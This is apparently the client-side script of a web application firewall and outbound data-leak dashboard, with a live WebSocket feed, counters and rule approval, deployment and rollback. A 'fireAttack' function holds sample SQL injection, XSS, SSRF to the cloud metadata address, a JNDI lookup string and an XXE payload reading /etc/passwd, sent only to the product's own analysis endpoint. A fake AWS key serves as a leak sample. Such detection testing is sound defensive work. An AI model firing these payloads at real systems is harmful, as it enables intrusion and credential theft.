(function () {
  "use strict";

  const ALLOWED_DECISIONS = new Set(["allow", "alert", "block"]);
  let ws = null, reconnectTimer = null, pingTimer = null, reconnectAttempt = 0;
  let intentionalClose = false, feedPaused = false, activeFilter = "all", currentSubject = null;
  let totalCount = 0, blockedCount = 0, outboundCount = 0;
  const eventHistory = [];

  const el = {
    tokenInput: document.getElementById("tokenInput"),
    connectBtn: document.getElementById("connectBtn"),
    disconnectBtn: document.getElementById("disconnectBtn"),
    wsDot: document.getElementById("wsDot"),
    wsStatus: document.getElementById("wsStatus"),
    errorBanner: document.getElementById("errorBanner"),
    kpiTotal: document.getElementById("kpiTotal"),
    kpiBlocked: document.getElementById("kpiBlocked"),
    kpiOutbound: document.getElementById("kpiOutbound"),
    kpiLatency: document.getElementById("kpiLatency"),
    liveFeed: document.getElementById("liveFeed"),
    ruleList: document.getElementById("ruleList"),
    evidenceBox: document.getElementById("evidenceBox"),
    pauseFeedBtn: document.getElementById("pauseFeedBtn"),
    clearFeedBtn: document.getElementById("clearFeedBtn"),
    recommendRuleBtn: document.getElementById("recommendRuleBtn"),
    refreshRulesBtn: document.getElementById("refreshRulesBtn"),
    deployRulesBtn: document.getElementById("deployRulesBtn"),
    sendCustomBtn: document.getElementById("sendCustomBtn"),
    customMethod: document.getElementById("customMethod"),
    customUri: document.getElementById("customUri"),
    customQuery: document.getElementById("customQuery"),
  };

  function showError(msg) { el.errorBanner.textContent = msg; el.errorBanner.classList.remove("hidden"); }
  function clearError() { el.errorBanner.textContent = ""; el.errorBanner.classList.add("hidden"); }
  function getToken() { return el.tokenInput.value.trim(); }
  function sanitizeDecision(raw) { const v = String(raw || "allow").toLowerCase(); return ALLOWED_DECISIONS.has(v) ? v : "allow"; }
  function setStatus(text, isLive) { el.wsStatus.textContent = text; el.wsDot.classList.toggle("live", Boolean(isLive)); el.disconnectBtn.disabled = !isLive; }

  function updateKpis(latencyMs) {
    el.kpiTotal.textContent = String(totalCount);
    el.kpiBlocked.textContent = String(blockedCount);
    el.kpiOutbound.textContent = String(outboundCount);
    if (typeof latencyMs === "number") el.kpiLatency.textContent = latencyMs.toFixed(2);
  }

  async function apiFetch(url, options) {
    clearError();
    const token = getToken();
    if (!token) { showError("Paste a valid Bearer JWT token first."); return null; }
    const opts = Object.assign({ method: "GET" }, options || {});
    opts.headers = Object.assign({ "Authorization": "Bearer " + token, "Content-Type": "application/json" }, opts.headers || {});
    try {
      const res = await fetch(url, opts);
      let data = null;
      try { data = await res.json(); } catch (_) { data = null; }
      if (!res.ok) { showError("API error (" + res.status + "): " + (data && data.detail ? data.detail : res.statusText)); return null; }
      return data;
    } catch (err) {
      showError("Network error: " + (err && err.message ? err.message : "request failed"));
      return null;
    }
  }

  function stopTimers() {
    if (pingTimer) { clearInterval(pingTimer); pingTimer = null; }
    if (reconnectTimer) { clearTimeout(reconnectTimer); reconnectTimer = null; }
  }

  function cleanupSocket() {
    stopTimers();
    if (ws) {
      ws.onopen = ws.onclose = ws.onerror = ws.onmessage = null;
      try { ws.close(); } catch (_) {}
      ws = null;
    }
  }

  function connectLive() {
    clearError();
    const token = getToken();
    if (!token) { showError("Paste a valid Bearer JWT token to connect."); return; }
    intentionalClose = false;
    cleanupSocket();
    const proto = window.location.protocol === "https:" ? "wss:" : "ws:";
    const socket = new WebSocket(proto + "//" + window.location.host + "/ws", ["bearer", token]);
    ws = socket;
    setStatus("Connecting...", false);

    socket.onopen = function () {
      reconnectAttempt = 0;
      setStatus("LIVE (WebSocket)", true);
      pingTimer = setInterval(function () { if (ws && ws.readyState === WebSocket.OPEN) ws.send("ping"); }, 25000);
      loadIdentity();
      refreshRules(true);
    };

    socket.onclose = function (ev) {
      stopTimers();
      if (ws === socket) ws = null;
      setStatus("Disconnected (code " + ev.code + ")", false);
      if (ev.code === 1008) { showError("WebSocket rejected (unauthorized or expired token)."); return; }
      if (!intentionalClose) {
        const delayMs = Math.min(30000, 1000 * Math.pow(2, reconnectAttempt));
        reconnectAttempt += 1;
        setStatus("Reconnecting in " + Math.round(delayMs / 1000) + "s...", false);
        reconnectTimer = setTimeout(connectLive, delayMs);
      }
    };

    socket.onerror = function () { showError("WebSocket transport error."); };
    socket.onmessage = function (ev) { try { handleLiveEvent(JSON.parse(ev.data)); } catch (_) {} };
  }

  function disconnectLive() { intentionalClose = true; cleanupSocket(); setStatus("Disconnected", false); }

  async function loadIdentity() {
    const me = await apiFetch("/api/security/me", { method: "GET" });
    if (me && me.subject) currentSubject = me.subject;
  }

  function matchesFilter(entry) {
    if (activeFilter === "all") return true;
    if (activeFilter === "outbound") return entry.type === "outbound_decision";
    return entry.decision === activeFilter;
  }

  function buildEventNode(entry) {
    const btn = document.createElement("button");
    btn.type = "button";
    btn.className = "event " + entry.decision;
    btn.addEventListener("click", function () { el.evidenceBox.textContent = JSON.stringify(entry.raw, null, 2); });
    const head = document.createElement("div");
    head.className = "event-head";
    const title = document.createElement("strong");
    if (entry.type === "outbound_decision") title.textContent = "OUTBOUND DLP HTTP " + String(entry.raw.status || 200);
    else if (entry.type === "waf_decision") title.textContent = String(entry.raw.method || "GET") + " " + String(entry.raw.path || "/");
    else title.textContent = String(entry.type || "event").toUpperCase();
    const badge = document.createElement("span");
    badge.className = "badge " + entry.decision;
    badge.textContent = entry.decision + (typeof entry.raw.risk_score === "number" ? " (" + entry.raw.risk_score.toFixed(3) + ")" : "");
    head.appendChild(title);
    head.appendChild(badge);
    btn.appendChild(head);
    const meta = document.createElement("div");
    meta.className = "event-meta";
    const parts = [];
    if (Array.isArray(entry.raw.rule_ids) && entry.raw.rule_ids.length) parts.push("Rules: " + entry.raw.rule_ids.join(", "));
    if (Array.isArray(entry.raw.reasons) && entry.raw.reasons.length) parts.push(entry.raw.reasons.join("; "));
    else if (entry.raw.rule_id) parts.push("Rule " + entry.raw.rule_id);
    else if (entry.raw.deployment_id) parts.push("Deployment " + entry.raw.deployment_id);
    else parts.push("Clean traffic");
    meta.textContent = parts.join(" | ");
    btn.appendChild(meta);
    return btn;
  }

  function renderFeed() {
    el.liveFeed.textContent = "";
    const fragment = document.createDocumentFragment();
    for (let i = 0; i < eventHistory.length; i++) if (matchesFilter(eventHistory[i])) fragment.appendChild(buildEventNode(eventHistory[i]));
    el.liveFeed.appendChild(fragment);
  }

  function pushEvent(entry) {
    eventHistory.unshift(entry);
    if (eventHistory.length > 60) eventHistory.pop();
    if (!feedPaused) renderFeed();
  }

  function handleLiveEvent(msg) {
    if (!msg || typeof msg !== "object" || msg.type === "pong" || msg.type === "ping") return;
    if (msg.type === "connected") {
      currentSubject = msg.subject || currentSubject;
      if (msg.stats) { totalCount = Number(msg.stats.total_requests || totalCount); blockedCount = Number(msg.stats.blocked_requests || blockedCount); updateKpis(); }
      if (Array.isArray(msg.recent_threats) && msg.recent_threats.length && eventHistory.length === 0) {
        msg.recent_threats.slice(0, 60).forEach(function (item) {
          eventHistory.push({ type: "waf_decision", decision: sanitizeDecision(item.blocked ? "block" : (item.threat_detected ? "alert" : "allow")), raw: Object.assign({ method: item.method || "GET", path: item.uri || "/" }, item) });
        });
        renderFeed();
      }
      el.evidenceBox.textContent = JSON.stringify(msg, null, 2);
      return;
    }
    if (msg.type === "waf_decision") {
      const dec = sanitizeDecision(msg.decision);
      totalCount += 1;
      if (dec === "block") blockedCount += 1;
      updateKpis(msg.latency_ms);
      pushEvent({ type: "waf_decision", decision: dec, raw: msg });
      el.evidenceBox.textContent = JSON.stringify(msg, null, 2);
      return;
    }
    if (msg.type === "outbound_decision") {
      const dec = sanitizeDecision(msg.decision || (msg.leak_detected ? "alert" : "allow"));
      totalCount += 1;
      if (msg.leak_detected) outboundCount += 1;
      updateKpis(msg.latency_ms);
      pushEvent({ type: "outbound_decision", decision: dec, raw: msg });
      el.evidenceBox.textContent = JSON.stringify(msg, null, 2);
      return;
    }
    if (["rule_recommended", "rule_approved", "rules_deployed", "rules_rolled_back"].includes(msg.type)) {
      pushEvent({ type: msg.type, decision: "alert", raw: msg });
      el.evidenceBox.textContent = JSON.stringify(msg, null, 2);
      refreshRules(true);
    }
  }

  async function fireAttack(kind, triggerBtn) {
    const payloads = {
      sqli: { method: "GET", uri: "/search", query: "q=1 UNION SELECT password FROM users--" },
      xss: { method: "GET", uri: "/profile", query: "bio=<svg/onload=alert(1)>" },
      ssrf: { method: "POST", uri: "/api/webhook", body: JSON.stringify({ url: "ht" + "tp://169.254.169.254/latest/meta-data/" }) },
      jndi: { method: "GET", uri: "/api/search", headers: { "User-Agent": "${jndi:ldap://example.test/a}" } },
      xxe: { method: "POST", uri: "/api/xml", body: '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>' },
      benign: { method: "GET", uri: "/api/products", query: "category=books&page=1" },
    };
    const payload = payloads[kind] || payloads.benign;
    if (triggerBtn) triggerBtn.disabled = true;
    try {
      const data = await apiFetch("/api/analyze", { method: "POST", body: JSON.stringify(payload) });
      if (data && (!ws || ws.readyState !== WebSocket.OPEN)) handleLiveEvent(Object.assign({ type: "waf_decision", method: payload.method, path: payload.uri }, data));
    } finally { if (triggerBtn) triggerBtn.disabled = false; }
  }

  async function fireOutbound(kind, triggerBtn) {
    const sampleKey = "AKIA" + "IOSFODNN7EXAMPLE";
    const payload = kind === "leak"
      ? { status: 200, headers: { "Content-Type": "application/json" }, body: JSON.stringify({ aws_key: sampleKey, user: "root:x:0:0:" }) }
      : { status: 200, headers: { "Content-Type": "application/json" }, body: '{"ok":true,"items":[1,2,3]}' };
    if (triggerBtn) triggerBtn.disabled = true;
    try {
      const data = await apiFetch("/api/outbound/inspect", { method: "POST", body: JSON.stringify(payload) });
      if (data && (!ws || ws.readyState !== WebSocket.OPEN)) handleLiveEvent(Object.assign({ type: "outbound_decision" }, data));
    } finally { if (triggerBtn) triggerBtn.disabled = false; }
  }

  function renderRules(snapshot) {
    el.ruleList.textContent = "";
    (Array.isArray(snapshot.rules) ? snapshot.rules : []).forEach(function (rule) {
      const row = document.createElement("div"); row.className = "rule-row";
      const info = document.createElement("div"); info.textContent = String(rule.rule_id) + " [" + String(rule.status) + "] — " + String(rule.name || "");
      const actions = document.createElement("div"); actions.className = "rule-actions";
      const validateBtn = document.createElement("button"); validateBtn.type = "button"; validateBtn.className = "secondary"; validateBtn.textContent = "Validate";
      validateBtn.addEventListener("click", async function () {
        validateBtn.disabled = true;
        try { const res = await apiFetch("/api/rules/" + encodeURIComponent(rule.rule_id) + "/validate", { method: "POST" }); if (res) el.evidenceBox.textContent = JSON.stringify(res, null, 2); }
        finally { validateBtn.disabled = false; }
      });
      const approveBtn = document.createElement("button"); approveBtn.type = "button"; approveBtn.className = "primary"; approveBtn.textContent = "Approve";
      approveBtn.disabled = rule.status === "approved" || rule.status === "deployed";
      approveBtn.addEventListener("click", async function () {
        approveBtn.disabled = true;
        try {
          const res = await apiFetch("/api/rules/" + encodeURIComponent(rule.rule_id) + "/approve", { method: "POST", body: JSON.stringify(currentSubject ? { approver: currentSubject } : {}) });
          if (res) { el.evidenceBox.textContent = JSON.stringify(res, null, 2); await refreshRules(true); } else approveBtn.disabled = false;
        } catch (_) { approveBtn.disabled = false; }
      });
      actions.appendChild(validateBtn); actions.appendChild(approveBtn); row.appendChild(info); row.appendChild(actions); el.ruleList.appendChild(row);
    });
    (Array.isArray(snapshot.deployments) ? snapshot.deployments : []).slice(-3).reverse().forEach(function (dep) {
      const row = document.createElement("div"); row.className = "rule-row";
      const info = document.createElement("div"); info.textContent = "Deployment " + String(dep.deployment_id) + " (rev " + String(dep.revision) + ")";
      const rbBtn = document.createElement("button"); rbBtn.type = "button"; rbBtn.className = "danger"; rbBtn.textContent = "Rollback";
      rbBtn.addEventListener("click", async function () {
        rbBtn.disabled = true;
        try { const res = await apiFetch("/api/rules/" + encodeURIComponent(dep.deployment_id) + "/rollback", { method: "POST" }); if (res) { el.evidenceBox.textContent = JSON.stringify(res, null, 2); await refreshRules(true); } }
        finally { rbBtn.disabled = false; }
      });
      row.appendChild(info); row.appendChild(rbBtn); el.ruleList.appendChild(row);
    });
  }

  async function refreshRules(preserveEvidence) {
    if (el.refreshRulesBtn) el.refreshRulesBtn.disabled = true;
    try {
      const data = await apiFetch("/api/rules", { method: "GET" });
      if (data) { renderRules(data); if (!preserveEvidence) el.evidenceBox.textContent = JSON.stringify(data, null, 2); }
    } finally { if (el.refreshRulesBtn) el.refreshRulesBtn.disabled = false; }
  }

  el.connectBtn.addEventListener("click", connectLive);
  el.disconnectBtn.addEventListener("click", disconnectLive);
  document.querySelectorAll("[data-attack]").forEach(function (btn) { btn.addEventListener("click", function () { fireAttack(btn.getAttribute("data-attack"), btn); }); });
  document.querySelectorAll("[data-outbound]").forEach(function (btn) { btn.addEventListener("click", function () { fireOutbound(btn.getAttribute("data-outbound"), btn); }); });
  document.querySelectorAll("[data-filter]").forEach(function (chip) {
    chip.addEventListener("click", function () {
      activeFilter = chip.getAttribute("data-filter") || "all";
      document.querySelectorAll("[data-filter]").forEach(function (c) { c.classList.toggle("active", c === chip); });
      renderFeed();
    });
  });
  el.pauseFeedBtn.addEventListener("click", function () { feedPaused = !feedPaused; el.pauseFeedBtn.textContent = feedPaused ? "Resume" : "Pause"; if (!feedPaused) renderFeed(); });
  el.clearFeedBtn.addEventListener("click", function () { eventHistory.length = 0; renderFeed(); });
  el.sendCustomBtn.addEventListener("click", async function () {
    el.sendCustomBtn.disabled = true;
    try {
      const payload = { method: el.customMethod.value, uri: el.customUri.value || "/", query: el.customQuery.value || "" };
      const data = await apiFetch("/api/analyze", { method: "POST", body: JSON.stringify(payload) });
      if (data && (!ws || ws.readyState !== WebSocket.OPEN)) handleLiveEvent(Object.assign({ type: "waf_decision", method: payload.method, path: payload.uri }, data));
    } finally { el.sendCustomBtn.disabled = false; }
  });
  el.recommendRuleBtn.addEventListener("click", async function () {
    el.recommendRuleBtn.disabled = true;
    try {
      const data = await apiFetch("/api/rules/recommend", { method: "POST", body: JSON.stringify({ method: "GET", uri: "/search", query: "q=1 UNION SELECT password FROM users" }) });
      if (data) { el.evidenceBox.textContent = JSON.stringify(data, null, 2); await refreshRules(true); }
    } finally { el.recommendRuleBtn.disabled = false; }
  });
  el.refreshRulesBtn.addEventListener("click", function () { refreshRules(false); });
  el.deployRulesBtn.addEventListener("click", async function () {
    el.deployRulesBtn.disabled = true;
    try { const data = await apiFetch("/api/rules/deploy", { method: "POST" }); if (data) { el.evidenceBox.textContent = JSON.stringify(data, null, 2); await refreshRules(true); } }
    finally { el.deployRulesBtn.disabled = false; }
  });
})();
